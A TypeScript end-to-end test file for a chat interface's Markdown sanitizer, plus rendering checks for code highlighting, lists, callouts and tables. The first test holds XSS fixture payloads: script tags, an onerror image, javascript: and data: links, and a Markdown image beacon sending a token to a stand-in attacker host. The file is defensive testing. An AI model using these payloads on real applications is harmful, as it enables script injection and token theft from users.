import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import type { Browser } from "playwright";
import { launchE2EBrowser, withScenario } from "./helpers";

let browser: Browser;

beforeAll(async () => {
  browser = await launchE2EBrowser();
});

afterAll(async () => {
  await browser?.close();
});

describe("E2E: Markdown injection & exfiltration guard", () => {
  test("neutralizes raw HTML, script/javascript: payloads, and remote Markdown images", async () => {
    const externalRequests: string[] = [];

    await withScenario(
      browser,
      {
        viewport: { width: 1024, height: 700 },
        beforeNavigate(server, page) {
          page.on("request", (req) => {
            const url = req.url();
            if (!url.startsWith(server.url) && !url.startsWith("data:")) {
              externalRequests.push(url);
            }
          });

          const main = server.hub.getSession("main");
          if (!main) throw new Error("main session missing");

          server.simulator.appendDurable(main, "message.created", {
            message_id: "msg_xss_guard",
            role: "assistant",
            origin: "user",
            parts: [
              {
                type: "text",
                text: [
                  'Raw HTML: <script>window.__xssExecuted = true;</script><img src="https://evil.example.test/pixel.png" onerror="window.__xssExecuted = true">',
                  "",
                  "Remote image: ![exfil-tracker](https://evil.example.test/beacon.png?token=secret)",
                  "",
                  "Bad links: [js-link](javascript:window.__xssExecuted=true) and [data-link](data:text/html,<script>window.__xssExecuted=true</script>)",
                  "",
                  "Safe link: [Project Docs](https://docs.example.com/guide)",
                ].join("\n"),
              },
            ],
          });
        },
      },
      async ({ page }) => {
        const msgLocator = page.locator('[data-message-id="msg_xss_guard"]');
        await msgLocator.waitFor({ state: "visible", timeout: 15000 });
        await page.waitForTimeout(150);

        const audit = await page.evaluate(() => {
          const msg = document.querySelector<HTMLElement>('[data-message-id="msg_xss_guard"]');
          if (!msg) throw new Error("msg_xss_guard missing");

          const unsafeTags = msg.querySelectorAll("script, iframe, object, embed, img").length;
          const anchors = Array.from(msg.querySelectorAll<HTMLAnchorElement>("a")).map((a) => ({
            href: a.getAttribute("href") ?? "",
            rel: a.getAttribute("rel") ?? "",
            host: a.dataset.linkHost ?? "",
            inertImage: a.dataset.inertImage === "true",
            text: a.textContent ?? "",
          }));

          return {
            xssExecuted: Boolean((window as unknown as { __xssExecuted?: unknown }).__xssExecuted),
            unsafeTags,
            anchors,
            text: msg.textContent ?? "",
          };
        });

        expect(audit.xssExecuted).toBe(false);
        expect(audit.unsafeTags).toBe(0);
        expect(externalRequests).toEqual([]);

        // No javascript: or data: links may survive sanitization
        const dangerousLinks = audit.anchors.filter(
          (a) =>
            a.href.toLowerCase().startsWith("javascript:") ||
            a.href.toLowerCase().startsWith("data:"),
        );
        expect(dangerousLinks).toEqual([]);

        // Remote Markdown image must render as an inert placeholder/link with visible host
        const inertImage = audit.anchors.find((a) => a.inertImage);
        expect(inertImage).toBeDefined();
        expect(inertImage?.host).toBe("evil.example.test");
        expect(inertImage?.text).toContain("evil.example.test");

        // Safe link stays intact with strict rel and visible host
        const safeLink = audit.anchors.find((a) => a.href === "https://docs.example.com/guide");
        expect(safeLink).toBeDefined();
        expect(safeLink?.rel).toBe("noopener noreferrer nofollow");
        expect(safeLink?.text).toContain("docs.example.com");
      },
    );
  }, 30000);

  test("lazy-highlights fenced code & JSON artifacts, toggles wrap/collapse, and renders lists, callouts, and aligned tables", async () => {
    const externalRequests: string[] = [];
    const highlightChunkRequests: string[] = [];
    const tallSnippet = Array.from({ length: 45 }, (_, i) => `const line${i + 1} = ${i + 1};`).join(
      "\n",
    );

    await withScenario(
      browser,
      {
        viewport: { width: 390, height: 844 },
        async beforeNavigate(server, page) {
          page.on("request", (req) => {
            const url = req.url();
            if (!url.startsWith(server.url) && !url.startsWith("data:")) {
              externalRequests.push(url);
            }
            if (/\/assets\/highlight-[A-Za-z0-9_-]+\.js$/.test(url)) {
              highlightChunkRequests.push(url);
            }
          });

          const main = server.hub.getSession("main");
          if (!main) throw new Error("main session missing");

          const jsonText = JSON.stringify({ service: "unharness", ok: true, count: 7 }, null, 2);
          const jsonArt = await server.simulator.createArtifact(main, {
            artifact_id: "art_status_json",
            kind: "json",
            title: "status.json",
            mime_type: "application/json",
            body: jsonText,
            inline_preview: jsonText,
          });

          server.simulator.appendDurable(main, "message.created", {
            message_id: "msg_rich_md",
            role: "assistant",
            origin: "user",
            parts: [
              {
                type: "text",
                text: [
                  "> [!NOTE]",
                  "> Lazy highlighting & callout check.",
                  "",
                  "- [ ] Unchecked task",
                  "- [x] Checked task",
                  "  1. Nested ordered step",
                  "",
                  "| ColumnAlpha | ColumnBeta | ColumnGamma | ColumnDelta | ColumnEpsilon |",
                  "| :--- | :---: | ---: | --- | --- |",
                  "| left | center | 42 | extra_wide_value_one | extra_wide_value_two |",
                  "",
                  "```ts",
                  tallSnippet,
                  "```",
                ].join("\n"),
              },
              { type: "artifact", artifact_id: jsonArt.artifact_id },
            ],
          });
        },
      },
      async ({ page }) => {
        const msg = page.locator('[data-message-id="msg_rich_md"]');
        await msg.waitFor({ state: "visible", timeout: 15000 });

        // Wait for lazy-loaded highlighter chunk to upgrade code block & JSON artifact preview.
        await msg.locator('code[data-highlighted="true"]').first().waitFor({
          state: "visible",
          timeout: 10000,
        });
        expect(highlightChunkRequests.length).toBeGreaterThanOrEqual(1);
        expect(externalRequests).toEqual([]);

        // Verify syntax tokens on fenced code block and JSON artifact preview.
        expect(
          await msg.locator('[data-code-lang="ts"] [data-token="keyword"]').count(),
        ).toBeGreaterThan(0);
        expect(
          await page.locator('[data-artifact-kind="json"] [data-token="property"]').count(),
        ).toBeGreaterThan(0);

        // Verify word-wrap toggle.
        const pre = msg.locator('[data-code-lang="ts"] pre');
        expect(await pre.getAttribute("data-code-wrapped")).toBe("false");
        await msg.locator('[data-testid="wrap-code-button"]').click();
        expect(await pre.getAttribute("data-code-wrapped")).toBe("true");

        // Verify tall code block (>40 lines) collapses by default and expands on click.
        expect(await pre.getAttribute("data-code-collapsed")).toBe("true");
        expect(await pre.textContent()).not.toContain("const line45 = 45;");
        await msg.locator('[data-testid="expand-code-button"]').click();
        expect(await pre.getAttribute("data-code-collapsed")).toBe("false");
        expect(await pre.textContent()).toContain("const line45 = 45;");

        // Verify callout, task list, nested ordered list, aligned table, CSV/TSV buttons, and mobile scroll fade.
        expect(await msg.locator('[data-callout="note"]').count()).toBe(1);
        expect(await msg.locator('[data-task-item="unchecked"]').count()).toBe(1);
        expect(await msg.locator('[data-task-item="checked"]').count()).toBe(1);
        expect(await msg.locator("ul ol li").count()).toBe(1);
        expect(await msg.locator('th[data-align="center"]').count()).toBe(1);
        expect(await msg.locator('td[data-align="right"]').count()).toBe(1);
        expect(await msg.locator('[data-testid="copy-table-csv"]').count()).toBe(1);
        expect(await msg.locator('[data-testid="copy-table-tsv"]').count()).toBe(1);
        expect(await msg.locator('[data-testid="table-scroll-fade"]').count()).toBe(1);
      },
    );
  }, 30000);
});
